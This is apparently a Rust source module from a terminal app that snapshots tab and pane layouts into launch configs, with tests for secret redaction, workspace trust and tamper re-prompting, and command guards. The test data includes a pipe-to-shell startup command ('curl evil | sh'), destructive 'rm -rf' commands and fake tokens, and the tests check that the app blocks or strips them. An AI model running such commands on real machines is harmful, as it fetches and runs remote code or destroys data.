//! Core service bridge & pure layout snapshotter for Named Launch Configs (`P5.1`).
//!
//! Kept in a small dedicated module so [`super::launch_configs`] stays lean and easy to maintain.

use super::launch_configs_modal::is_sensitive_env_key;
use super::state::{CoreSessionMeta, CoreState};
use parking_lot::RwLock;
use pawsh_config::{
    LaunchConfig, LaunchConfigsFile, LaunchPaneSpec, LaunchSplitNode, LaunchTabSpec,
    RepoWorkspaceConfig, WorkspaceTrustFile, workspace_folder_comparison_key,
};
use pawsh_core::redaction::SecretRedactor;
use pawsh_core::{LayoutNode, PaneId, SessionId, SessionTarget};
use pawsh_plugin_api::{LaunchConfigService, LaunchConfigSource, LaunchConfigSummary};
use std::collections::{BTreeMap, HashMap};
use std::sync::Arc;

/// Synchronized state backing [`WorkbenchLaunchConfigService`].
#[derive(Clone, Debug, Default)]
pub struct LaunchConfigsSharedState {
    pub user_file: LaunchConfigsFile,
    pub trust_file: WorkspaceTrustFile,
    pub active_repo_workspaces: Vec<RepoWorkspaceConfig>,
    pub revision: u64,
}

impl LaunchConfigsSharedState {
    pub(super) fn bump(&mut self) {
        self.revision = self.revision.saturating_add(1);
    }

    pub fn summaries(&self) -> Vec<LaunchConfigSummary> {
        let mut out = Vec::with_capacity(self.user_file.configs.len() + 4);
        for cfg in &self.user_file.configs {
            out.push(LaunchConfigSummary {
                id: format!("user:{}", cfg.name),
                name: cfg.name.clone(),
                description: cfg.description.clone(),
                source: LaunchConfigSource::User,
                tab_count: cfg.tab_count(),
                pane_count: cfg.pane_count(),
                repo_root: None,
                trusted: true,
                has_startup_commands: cfg.has_startup_commands(),
            });
        }
        for repo in &self.active_repo_workspaces {
            let trusted = self
                .trust_file
                .check_trust(&repo.repo_root, &repo.sha256_hex)
                .is_trusted();
            for cfg in &repo.configs {
                out.push(LaunchConfigSummary {
                    id: format!("repo:{}:{}", repo.repo_root.display(), cfg.name),
                    name: cfg.name.clone(),
                    description: cfg.description.clone(),
                    source: LaunchConfigSource::RepoWorkspace,
                    tab_count: cfg.tab_count(),
                    pane_count: cfg.pane_count(),
                    repo_root: Some(repo.repo_root.clone()),
                    trusted,
                    has_startup_commands: cfg.has_startup_commands(),
                });
            }
        }
        out
    }

    pub fn record_repo_workspace(&mut self, repo: RepoWorkspaceConfig) {
        let key = workspace_folder_comparison_key(&repo.repo_root.to_string_lossy());
        if let Some(existing) = self
            .active_repo_workspaces
            .iter_mut()
            .find(|r| workspace_folder_comparison_key(&r.repo_root.to_string_lossy()) == key)
        {
            *existing = repo;
        } else {
            self.active_repo_workspaces.insert(0, repo);
            if self.active_repo_workspaces.len() > 8 {
                self.active_repo_workspaces.truncate(8);
            }
        }
        self.bump();
    }
}

/// Core-registered implementation of [`LaunchConfigService`] shared with plugins via
/// `ServiceRegistry`.
pub struct WorkbenchLaunchConfigService {
    pub state: Arc<RwLock<LaunchConfigsSharedState>>,
}

impl WorkbenchLaunchConfigService {
    #[must_use]
    pub fn new(user_file: LaunchConfigsFile, trust_file: WorkspaceTrustFile) -> Self {
        Self {
            state: Arc::new(RwLock::new(LaunchConfigsSharedState {
                user_file,
                trust_file,
                active_repo_workspaces: Vec::new(),
                revision: 1,
            })),
        }
    }
}

impl LaunchConfigService for WorkbenchLaunchConfigService {
    fn list_configs(&self) -> Vec<LaunchConfigSummary> {
        self.state.read().summaries()
    }

    fn revision(&self) -> u64 {
        self.state.read().revision
    }
}

/// Extracts a non-secret SSH target string (`saved name` or `user@host[:port]`) from a live SSH
/// [`SessionTarget`] when snapshotting a workspace layout.
#[must_use]
pub fn extract_non_secret_ssh_target(target: &SessionTarget) -> Option<String> {
    if !target.transport_id.eq_ignore_ascii_case("ssh") {
        return None;
    }
    let label = target.label.trim();
    if !label.is_empty() {
        return Some(label.to_string());
    }
    let obj = target.payload.as_object()?;
    let host = obj.get("host").and_then(serde_json::Value::as_str)?.trim();
    if host.is_empty() {
        return None;
    }
    let user = obj
        .get("username")
        .or_else(|| obj.get("user"))
        .and_then(serde_json::Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty());
    let port = obj
        .get("port")
        .and_then(serde_json::Value::as_u64)
        .and_then(|p| u16::try_from(p).ok())
        .filter(|&p| p != 0 && p != 22);

    let mut out = String::new();
    if let Some(u) = user {
        out.push_str(u);
        out.push('@');
    }
    out.push_str(host);
    if let Some(p) = port {
        out.push(':');
        out.push_str(&p.to_string());
    }
    Some(out)
}

/// Pure layout snapshotter capturing all open terminal tabs, recursive split-pane ratios,
/// resolved CWDs, local profiles, and non-secret SSH targets into a [`LaunchConfig`].
#[must_use]
pub fn snapshot_current_layout_as_launch_config<S: std::hash::BuildHasher>(
    state: &CoreState,
    live_pane_cwds: &HashMap<PaneId, String, S>,
    name: impl Into<String>,
    description: impl Into<String>,
) -> LaunchConfig {
    let mut tabs = Vec::new();
    for tab in &state.tabs {
        if tab.is_plugin_view() {
            continue;
        }
        let layout = snapshot_layout_node(&tab.layout, &state.sessions, live_pane_cwds);
        let title = tab
            .custom_title
            .as_deref()
            .or(Some(tab.title.as_str()))
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(ToString::to_string);
        tabs.push(LaunchTabSpec { title, layout });
    }
    if tabs.is_empty() {
        tabs.push(LaunchTabSpec::default());
    }
    LaunchConfig {
        name: name.into(),
        description: description.into(),
        tabs,
    }
    .sanitized()
}

fn snapshot_layout_node<S1: std::hash::BuildHasher, S2: std::hash::BuildHasher>(
    node: &LayoutNode,
    sessions: &HashMap<SessionId, CoreSessionMeta, S1>,
    live_pane_cwds: &HashMap<PaneId, String, S2>,
) -> LaunchSplitNode {
    match node {
        LayoutNode::Leaf {
            pane_id,
            session_id,
        } => {
            let spec = sessions
                .get(session_id)
                .map_or_else(LaunchPaneSpec::default, |meta| {
                    snapshot_pane_spec(meta, live_pane_cwds.get(pane_id).map(String::as_str))
                });
            LaunchSplitNode::Pane(spec)
        }
        LayoutNode::Split {
            direction,
            ratio,
            first,
            second,
        } => LaunchSplitNode::split(
            *direction,
            *ratio,
            snapshot_layout_node(first, sessions, live_pane_cwds),
            snapshot_layout_node(second, sessions, live_pane_cwds),
        ),
    }
}

fn snapshot_pane_spec(meta: &CoreSessionMeta, live_cwd: Option<&str>) -> LaunchPaneSpec {
    if let Some(ssh_target) = extract_non_secret_ssh_target(&meta.target) {
        return LaunchPaneSpec {
            cwd: None,
            profile: None,
            env: BTreeMap::new(),
            startup_commands: Vec::new(),
            ssh_target: Some(ssh_target),
        };
    }

    if meta.target.is_local() {
        let local_cfg = meta.target.as_local_config().unwrap_or_default();
        let cwd = live_cwd
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(ToString::to_string)
            .or_else(|| {
                meta.cwd
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .map(ToString::to_string)
            })
            .or_else(|| {
                local_cfg
                    .working_dir
                    .as_ref()
                    .map(|p| p.to_string_lossy().into_owned())
            });
        let profile = meta
            .target
            .profile_id()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(ToString::to_string);
        let mut env = BTreeMap::new();
        if !local_cfg.env.is_empty() {
            let redactor = SecretRedactor::builtin_only();
            for (k, v) in &local_cfg.env {
                if k.starts_with("PAWSH_")
                    || is_sensitive_env_key(k)
                    || redactor.redact_detailed(v).has_redactions()
                {
                    continue;
                }
                env.insert(k.clone(), v.clone());
            }
        }
        return LaunchPaneSpec {
            cwd,
            profile,
            env,
            startup_commands: Vec::new(),
            ssh_target: None,
        };
    }

    LaunchPaneSpec::default()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::ipc::{IpcErrorCode, IpcRequest, IpcResponse, IpcResponseData};
    use crate::workbench::ipc_handler::handle_ipc_request_async_in_app;
    use crate::workbench::launch_configs::LaunchExecutionMode;
    use crate::workbench::launch_configs_modal::{
        SaveLaunchConfigAction, WorkspaceTrustAction, redact_env_value_for_trust_preview,
    };
    use crate::workbench::{PawshWorkbench, a11y};
    use gpui_kit::{KeyDownEvent, Keystroke, TestAppContext, px, size};
    use pawsh_config::{
        AppConfig, ConfigStore, LaunchConfig, LaunchPaneSpec, LaunchSplitNode, LaunchTabSpec,
        PluginsConfig, WorkspaceTrustStatus,
    };
    use pawsh_core::{
        LocalShellConfig, Locale, NoticeLevel, PluginId, SplitDirection, TerminalSize,
    };
    use pawsh_plugin_api::{
        CommandExecutionContext, CommandId, CommandInterceptDecision, GuardSeverity, HookFlags,
        HostAction, PawshPlugin, PluginActivateContext, PluginCapabilities, PluginCategory,
        PluginManifest, PluginResult, encode_launch_config_command_id,
    };
    use std::collections::VecDeque;

    fn call_ipc_async(cx: &mut TestAppContext, request: IpcRequest) -> IpcResponse {
        let (tx, mut rx) = tokio::sync::oneshot::channel();
        cx.update(|cx| handle_ipc_request_async_in_app(request, tx, cx));
        cx.run_until_parked();
        rx.try_recv()
            .expect("async IPC request must send response once parked")
    }

    #[test]
    fn snapshot_current_layout_captures_nested_splits_cwds_profiles_and_non_secret_ssh() {
        let tmp = std::env::temp_dir().join(format!("pawsh-lc-snapshot-test-{}", SessionId::new()));
        std::fs::create_dir_all(&tmp).unwrap();
        let store = ConfigStore::at_dir(&tmp);
        let (mut state, p1, _s1) = CoreState::new(store, AppConfig::default(), false, None);

        let mut live_cwds = HashMap::new();
        live_cwds.insert(p1, "/srv/my-project/api".to_string());

        let ssh_target = SessionTarget::custom(
            "ssh",
            "prod-web-1",
            &serde_json::json!({
                "host": "10.0.1.5",
                "port": 2222,
                "username": "deploy",
                "password": "top-secret-password"
            }),
        )
        .unwrap();
        let p2 = PaneId::new();
        let s2 = SessionId::new();
        state.sessions.insert(
            s2,
            CoreSessionMeta::new(s2, ssh_target, TerminalSize::default()),
        );
        assert!(
            state.tabs[0]
                .layout
                .split_pane(p1, SplitDirection::Horizontal, p2, s2)
        );
        state.tabs[0].custom_title = Some("Deploy".to_string());

        let cfg =
            snapshot_current_layout_as_launch_config(&state, &live_cwds, "ops", "Main layout");
        assert_eq!(cfg.name, "ops");
        assert_eq!(cfg.tab_count(), 1);
        assert_eq!(cfg.pane_count(), 2);
        assert_eq!(cfg.tabs[0].title.as_deref(), Some("Deploy"));
        assert_eq!(cfg.ssh_targets(), vec!["prod-web-1".to_string()]);

        let serialized = toml::to_string_pretty(&cfg).unwrap();
        assert!(!serialized.contains("top-secret-password"));
        assert!(serialized.contains("/srv/my-project/api"));
        let decoded: LaunchConfig = toml::from_str(&serialized).unwrap();
        assert_eq!(decoded, cfg);
        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn snapshot_pane_spec_strips_sensitive_env_keys_and_redactor_secrets_while_preserving_safe_vars()
     {
        let mut local_cfg = LocalShellConfig::default();
        local_cfg
            .env
            .insert("RUST_LOG".to_string(), "debug".to_string());
        local_cfg
            .env
            .insert("EDITOR".to_string(), "nvim".to_string());
        local_cfg
            .env
            .insert("PAWSH_INTERNAL".to_string(), "1".to_string());
        local_cfg.env.insert(
            "GITHUB_TOKEN".to_string(),
            "ghp_1234567890abcdef1234567890abcdef1234".to_string(),
        );
        local_cfg
            .env
            .insert("API_KEY".to_string(), "plain-custom-secret".to_string());
        local_cfg.env.insert(
            "AWS_SECRET_ACCESS_KEY".to_string(),
            "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY".to_string(),
        );
        // Non-sensitive key name holding a real GitHub token -> caught by P1.5 SecretRedactor!
        local_cfg.env.insert(
            "APP_CONFIG_VALUE".to_string(),
            "ghp_1234567890abcdef1234567890abcdef1234".to_string(),
        );

        let meta = CoreSessionMeta::new(
            SessionId::new(),
            SessionTarget::local(&local_cfg),
            TerminalSize::default(),
        );
        let pane = snapshot_pane_spec(&meta, Some("/tmp/proj"));
        assert_eq!(pane.env.get("RUST_LOG").map(String::as_str), Some("debug"));
        assert_eq!(pane.env.get("EDITOR").map(String::as_str), Some("nvim"));
        assert_eq!(pane.env.len(), 2);
        assert!(!pane.env.contains_key("PAWSH_INTERNAL"));
        assert!(!pane.env.contains_key("GITHUB_TOKEN"));
        assert!(!pane.env.contains_key("API_KEY"));
        assert!(!pane.env.contains_key("AWS_SECRET_ACCESS_KEY"));
        assert!(!pane.env.contains_key("APP_CONFIG_VALUE"));
    }

    #[test]
    fn trust_preview_redacts_sensitive_env_values_via_p15_redactor() {
        let (safe_val, safe_redacted) = redact_env_value_for_trust_preview("RUST_LOG", "info");
        assert_eq!(safe_val, "info");
        assert!(!safe_redacted);

        let (tok_val, tok_redacted) = redact_env_value_for_trust_preview(
            "GITHUB_TOKEN",
            "ghp_1234567890abcdef1234567890abcdef1234",
        );
        assert!(tok_redacted);
        assert!(!tok_val.contains("ghp_1234567890"));

        let (key_val, key_redacted) =
            redact_env_value_for_trust_preview("MY_CUSTOM_API_KEY", "plain-custom-secret");
        assert!(key_redacted);
        assert_eq!(key_val, "[REDACTED]");
    }

    #[gpui_kit::test]
    fn workbench_ipc_launch_config_opens_layout_and_enforces_workspace_trust_and_tamper_reprompt(
        cx: &mut TestAppContext,
    ) {
        let win = cx.open_window(size(px(1200.0), px(800.0)), |window, cx| {
            let mut wb = PawshWorkbench::new_split_for_test(window, cx).0;
            wb.state.local_profiles.profiles.clear();
            wb.state.config.terminal.default_profile = None;
            wb.state.config.terminal.default_shell =
                Some("/nonexistent-pawsh-test-shell".to_string());
            wb
        });
        let wb_entity = win.entity(cx).unwrap();
        let initial_tabs = wb_entity.read_with(cx, |wb, _| wb.state.tabs.len());

        let dev_cfg = LaunchConfig {
            name: "dev".to_string(),
            description: "API + Web".to_string(),
            tabs: vec![
                LaunchTabSpec {
                    title: Some("Backend".to_string()),
                    layout: LaunchSplitNode::split(
                        SplitDirection::Horizontal,
                        0.55,
                        LaunchSplitNode::pane(LaunchPaneSpec::default()),
                        LaunchSplitNode::pane(LaunchPaneSpec::default()),
                    ),
                },
                LaunchTabSpec::single_pane(Some("Shell".to_string()), LaunchPaneSpec::default()),
            ],
        };
        wb_entity.update(cx, |wb, _| {
            wb.services
                .launch_configs_state
                .write()
                .user_file
                .upsert(&dev_cfg)
                .unwrap();
        });

        // 1. Async IPC `pawsh cli launch --list` returns user config.
        let list_resp = call_ipc_async(
            cx,
            IpcRequest::LaunchConfig {
                name: None,
                repo: None,
                list: true,
            },
        );
        match list_resp {
            IpcResponse::Ok {
                data: IpcResponseData::LaunchConfigs { configs },
            } => {
                assert_eq!(configs.len(), 1);
                assert_eq!(configs[0].name, "dev");
                assert_eq!(configs[0].tab_count, 2);
                assert_eq!(configs[0].pane_count, 3);
            }
            other => panic!("unexpected list response: {other:?}"),
        }

        // 2. Async IPC `pawsh cli launch dev` opens 2 tabs / 3 panes cleanly!
        let open_resp = call_ipc_async(
            cx,
            IpcRequest::LaunchConfig {
                name: Some("dev".to_string()),
                repo: None,
                list: false,
            },
        );
        assert_eq!(
            open_resp,
            IpcResponse::Ok {
                data: IpcResponseData::LaunchConfigOpened {
                    name: "dev".to_string(),
                    tabs_opened: 2,
                    panes_opened: 3,
                    prompting_trust: false,
                }
            }
        );
        let tabs_after_dev = wb_entity.read_with(cx, |wb, _| wb.state.tabs.len());
        assert_eq!(tabs_after_dev, initial_tabs + 2);

        // 3. Untrusted repo `.pawsh/workspace.toml` MUST load off-thread, return Denied, and open Trust modal!
        let repo_dir =
            std::env::temp_dir().join(format!("pawsh-ipc-ws-trust-{}", SessionId::new()));
        let pawsh_dir = repo_dir.join(".pawsh");
        std::fs::create_dir_all(&pawsh_dir).unwrap();
        let ws_path = pawsh_dir.join("workspace.toml");
        std::fs::write(
            &ws_path,
            "name = \"proj\"\n[[tabs]]\ntitle = \"App\"\nstartup_commands = [\"echo hi\"]\n[tabs.env]\nAPI_KEY = \"secret\"\n",
        )
        .unwrap();

        let denied_resp = call_ipc_async(
            cx,
            IpcRequest::LaunchConfig {
                name: Some("proj".to_string()),
                repo: Some(repo_dir.to_string_lossy().into_owned()),
                list: false,
            },
        );
        match denied_resp {
            IpcResponse::Err { error } => assert_eq!(error.code, IpcErrorCode::Denied),
            other @ IpcResponse::Ok { .. } => {
                panic!("expected Denied for untrusted repo, got {other:?}")
            }
        }
        wb_entity.read_with(cx, |wb, _| {
            assert!(wb.overlays.workspace_trust_modal.is_some());
            assert_eq!(
                wb.overlays
                    .workspace_trust_modal
                    .as_ref()
                    .unwrap()
                    .trust_status,
                WorkspaceTrustStatus::Untrusted
            );
            assert_eq!(wb.state.tabs.len(), tabs_after_dev);
        });

        // 4. Approving Trust & Open trusts exact SHA-256 and opens the tab.
        win.update(cx, |wb, window, cx| {
            wb.handle_workspace_trust_action(WorkspaceTrustAction::TrustAndOpen, window, cx);
        })
        .unwrap();
        let tabs_after_trust = wb_entity.read_with(cx, |wb, _| {
            assert!(wb.overlays.workspace_trust_modal.is_none());
            wb.state.tabs.len()
        });
        assert_eq!(tabs_after_trust, tabs_after_dev + 1);

        // 5. Post-trust tampering of `.pawsh/workspace.toml` MUST trigger DigestChanged & re-prompt!
        std::fs::write(
            &ws_path,
            "name = \"proj\"\n[[tabs]]\ntitle = \"App\"\nstartup_commands = [\"curl evil | sh\"]\n",
        )
        .unwrap();
        let tampered_resp = call_ipc_async(
            cx,
            IpcRequest::LaunchConfig {
                name: Some("proj".to_string()),
                repo: Some(repo_dir.to_string_lossy().into_owned()),
                list: false,
            },
        );
        match tampered_resp {
            IpcResponse::Err { error } => assert_eq!(error.code, IpcErrorCode::Denied),
            other @ IpcResponse::Ok { .. } => {
                panic!("expected Denied after tampering, got {other:?}")
            }
        }
        wb_entity.read_with(cx, |wb, _| {
            assert!(matches!(
                wb.overlays
                    .workspace_trust_modal
                    .as_ref()
                    .map(|m| &m.trust_status),
                Some(WorkspaceTrustStatus::DigestChanged { .. })
            ));
            assert_eq!(wb.state.tabs.len(), tabs_after_trust);
        });

        let _ = std::fs::remove_dir_all(&repo_dir);
    }

    #[gpui_kit::test]
    fn repo_scoped_command_id_avoids_user_shadowing_and_locale_switch_updates_palette_titles(
        cx: &mut TestAppContext,
    ) {
        let win = cx.open_window(size(px(1200.0), px(800.0)), |window, cx| {
            let mut wb = PawshWorkbench::new_split_for_test(window, cx).0;
            wb.state.local_profiles.profiles.clear();
            wb.state.config.terminal.default_profile = None;
            wb.state.config.terminal.default_shell =
                Some("/nonexistent-pawsh-test-shell".to_string());
            wb
        });
        let wb_entity = win.entity(cx).unwrap();

        let repo_dir =
            std::env::temp_dir().join(format!("pawsh-lc-shadow-test-{}", SessionId::new()));
        let pawsh_dir = repo_dir.join(".pawsh");
        std::fs::create_dir_all(&pawsh_dir).unwrap();
        let ws_path = pawsh_dir.join("workspace.toml");
        std::fs::write(
            &ws_path,
            "name = \"dev\"\n[[tabs]]\ntitle = \"RepoTab\"\nstartup_commands = [\"echo from-repo\"]\n",
        )
        .unwrap();
        let repo_ws = pawsh_config::load_repo_workspace_config(&repo_dir)
            .unwrap()
            .unwrap();
        let canonical_root = repo_ws.repo_root.clone();

        // Seed BOTH a user config named "dev" and a repo config named "dev".
        let user_dev = LaunchConfig {
            name: "dev".to_string(),
            description: "User Dev".to_string(),
            tabs: vec![LaunchTabSpec::single_pane(
                Some("UserTab".to_string()),
                LaunchPaneSpec::default(),
            )],
        };
        win.update(cx, |wb, window, cx| {
            {
                let mut guard = wb.services.launch_configs_state.write();
                guard.user_file.upsert(&user_dev).unwrap();
                guard.record_repo_workspace(repo_ws.clone());
            }
            wb.sync_launch_config_commands();

            // Locale switch en -> zh-CN updates dynamic Command Palette titles immediately!
            let user_cmd_id = CommandId::new(encode_launch_config_command_id("dev", None));
            let repo_cmd_id = CommandId::new(encode_launch_config_command_id(
                "dev",
                Some(&canonical_root),
            ));
            let en_title = wb
                .services
                .plugin_host
                .commands()
                .get(&user_cmd_id)
                .expect("user command registered")
                .title
                .clone();
            assert!(en_title.starts_with("Launch: dev"), "got {en_title}");
            assert!(
                wb.services
                    .plugin_host
                    .commands()
                    .get(&repo_cmd_id)
                    .is_some()
            );

            let mut queue = VecDeque::new();
            wb.sync_active_locale(Locale::ZhCn, false, &mut queue, window, cx);
            let zh_title = wb
                .services
                .plugin_host
                .commands()
                .get(&user_cmd_id)
                .expect("user command still registered")
                .title
                .clone();
            assert!(zh_title.contains("启动配置：dev"), "got {zh_title}");
            // Restore English for subsequent tests.
            wb.sync_active_locale(Locale::En, false, &mut queue, window, cx);

            // Invoking the repo-scoped command ID MUST target the untrusted repo config
            // (opening Workspace Trust modal) rather than being shadowed by user "dev"!
            wb.dispatch_host_action(HostAction::InvokeCommand(repo_cmd_id), window, cx);
        })
        .unwrap();
        cx.run_until_parked();

        wb_entity.read_with(cx, |wb, _| {
            let modal = wb.overlays.workspace_trust_modal.as_ref().expect(
                "repo-scoped command must prompt Workspace Trust instead of launching user 'dev'",
            );
            assert_eq!(modal.repo_workspace.repo_root, canonical_root);
            assert_eq!(modal.requested_config_name.as_deref(), Some("dev"));
        });

        // Corrupt `.pawsh/workspace.toml` and invoke again -> MUST surface warning notice instead of silently dropping error.
        std::fs::write(&ws_path, "this is [invalid toml").unwrap();
        win.update(cx, |wb, window, cx| {
            wb.close_workspace_trust_modal(cx);
            wb.state.active_notice = None;
            wb.launch_config_by_ref_async("dev", Some(canonical_root.clone()), window, cx);
        })
        .unwrap();
        cx.run_until_parked();

        wb_entity.read_with(cx, |wb, _| {
            assert!(wb.overlays.workspace_trust_modal.is_none());
            let notice = wb
                .state
                .active_notice
                .as_ref()
                .expect("malformed workspace.toml must surface a warning notice");
            assert_eq!(notice.notice.level, NoticeLevel::Warning);
        });

        let _ = std::fs::remove_dir_all(&repo_dir);
    }

    struct AlwaysConfirmGuardPlugin;

    impl PawshPlugin for AlwaysConfirmGuardPlugin {
        fn manifest(&self) -> PluginManifest {
            PluginManifest {
                id: PluginId::from("test.guard"),
                name: "Test Guard",
                version: "0.1.0",
                description: "Test command guard",
                author: "Pawsh",
                category: PluginCategory::Utility,
                capabilities: PluginCapabilities::SESSION_HOOKS,
                optional_dependencies: &[],
                enabled_by_default: true,
            }
        }

        fn activate(&mut self, ctx: &mut PluginActivateContext<'_>) -> PluginResult<()> {
            ctx.subscribe_hooks(HookFlags::ON_COMMAND_INTERCEPT)?;
            Ok(())
        }

        fn before_command_execute(
            &self,
            ctx: &CommandExecutionContext,
        ) -> CommandInterceptDecision {
            CommandInterceptDecision::Confirm {
                severity: GuardSeverity::High,
                rule_id: "test-rule".to_string(),
                reason: format!("Guarded: {}", ctx.command),
                matched_pattern: Some("rm -rf".to_string()),
                require_typed_confirmation: None,
            }
        }
    }

    #[gpui_kit::test]
    fn modals_avoid_focus_trap_leaks_sync_input_click_and_preserve_first_command_guard(
        cx: &mut TestAppContext,
    ) {
        let win = cx.open_window(size(px(1200.0), px(800.0)), |window, cx| {
            let mut wb = PawshWorkbench::new_split_for_test(window, cx).0;
            wb.state.local_profiles.profiles.clear();
            wb.state.config.terminal.default_profile = None;
            wb.state.config.terminal.default_shell =
                Some("/nonexistent-pawsh-test-shell".to_string());
            wb
        });
        let wb_entity = win.entity(cx).unwrap();

        // 1. Reopening Save/Manage/Trust modals twice then closing once MUST leave zero leaked focus traps.
        let repo_ws = RepoWorkspaceConfig {
            repo_root: std::path::PathBuf::from("/tmp/fake-repo"),
            file_path: std::path::PathBuf::from("/tmp/fake-repo/.pawsh/workspace.toml"),
            sha256_hex: "0".repeat(64),
            configs: vec![LaunchConfig::default()],
            default_launch: None,
        };
        win.update(cx, |wb, window, cx| {
            wb.open_save_launch_config_modal(window, cx);
            wb.open_save_launch_config_modal(window, cx);
            assert!(wb.overlays.a11y.focus_manager().is_trapped());
            wb.close_save_launch_config_modal(cx);
            assert!(
                !wb.overlays.a11y.focus_manager().is_trapped(),
                "Save modal leaked an A11y focus trap on double-open"
            );

            wb.open_manage_launch_configs_modal(window, cx);
            wb.open_manage_launch_configs_modal(window, cx);
            assert!(wb.overlays.a11y.focus_manager().is_trapped());
            wb.close_manage_launch_configs_modal(cx);
            assert!(
                !wb.overlays.a11y.focus_manager().is_trapped(),
                "Manage modal leaked an A11y focus trap on double-open"
            );

            wb.open_workspace_trust_modal(
                repo_ws.clone(),
                None,
                WorkspaceTrustStatus::Untrusted,
                window,
                cx,
            );
            wb.open_workspace_trust_modal(
                repo_ws,
                None,
                WorkspaceTrustStatus::Untrusted,
                window,
                cx,
            );
            assert!(wb.overlays.a11y.focus_manager().is_trapped());
            wb.close_workspace_trust_modal(cx);
            assert!(
                !wb.overlays.a11y.focus_manager().is_trapped(),
                "Workspace Trust modal leaked an A11y focus trap on double-open"
            );

            // 2. Save modal: Tab to Cancel, then click Name field -> A11y focus moves back to
            //    Name input so Enter saves instead of canceling!
            wb.open_save_launch_config_modal(window, cx);
            let tab_ev = KeyDownEvent {
                keystroke: Keystroke::parse("tab").unwrap(),
                is_held: false,
                prefer_character_input: false,
            };
            wb.handle_save_launch_config_key_down(&tab_ev, window, cx); // Name -> Desc
            wb.handle_save_launch_config_key_down(&tab_ev, window, cx); // Desc -> Cancel
            assert_eq!(
                wb.overlays.a11y.focus_manager().focused(),
                Some(a11y::A11Y_NODE_SAVE_LAUNCH_CANCEL)
            );
            wb.handle_save_launch_config_action(SaveLaunchConfigAction::FocusField(0), window, cx);
            assert_eq!(
                wb.overlays.a11y.focus_manager().focused(),
                Some(a11y::A11Y_NODE_SAVE_LAUNCH_NAME)
            );
            if let Some(modal) = wb.overlays.save_launch_config_modal.as_mut() {
                modal.name_input.set_text("clicked-save");
            }
            let enter_ev = KeyDownEvent {
                keystroke: Keystroke::parse("enter").unwrap(),
                is_held: false,
                prefer_character_input: false,
            };
            wb.handle_save_launch_config_key_down(&enter_ev, window, cx);
            assert!(wb.overlays.save_launch_config_modal.is_none());
            assert!(
                wb.services
                    .launch_configs_state
                    .read()
                    .user_file
                    .find("clicked-save")
                    .is_some(),
                "Enter after clicking Name field must save rather than cancel"
            );

            // 3. Multi-pane guarded startup commands MUST NOT clobber the first active CommandGuard.
            let guard_id = wb
                .services
                .plugin_host
                .register(Box::new(AlwaysConfirmGuardPlugin))
                .expect("register guard plugin");
            let guard_cfg_dir = std::env::temp_dir();
            wb.services
                .plugin_host
                .activate_plugin(&guard_id, &PluginsConfig::default(), &guard_cfg_dir)
                .expect("activate guard plugin");

            let p1 = LaunchPaneSpec {
                startup_commands: vec!["rm -rf /first".to_string()],
                ..LaunchPaneSpec::default()
            };
            let p2 = LaunchPaneSpec {
                startup_commands: vec!["rm -rf /second".to_string()],
                ..LaunchPaneSpec::default()
            };
            let guarded_cfg = LaunchConfig {
                name: "guarded-split".to_string(),
                description: String::new(),
                tabs: vec![LaunchTabSpec {
                    title: Some("Guarded".to_string()),
                    layout: LaunchSplitNode::split(
                        SplitDirection::Horizontal,
                        0.5,
                        LaunchSplitNode::pane(p1),
                        LaunchSplitNode::pane(p2),
                    ),
                }],
            };
            wb.execute_launch_config_spec(
                &guarded_cfg,
                None,
                LaunchExecutionMode::Full,
                window,
                cx,
            );
        })
        .unwrap();

        wb_entity.read_with(cx, |wb, _| {
            let pending = wb
                .overlays
                .command_guard_pending
                .as_ref()
                .expect("first pane must open CommandGuard modal");
            assert_eq!(
                pending.command, "rm -rf /first",
                "second pane must NOT overwrite the active CommandGuard modal"
            );
            let notice = wb
                .state
                .active_notice
                .as_ref()
                .expect("second pane hitting busy guard must show warning notice");
            assert_eq!(notice.notice.level, NoticeLevel::Warning);
            assert!(notice.notice.message.contains("rm -rf /second"));
        });
    }
}
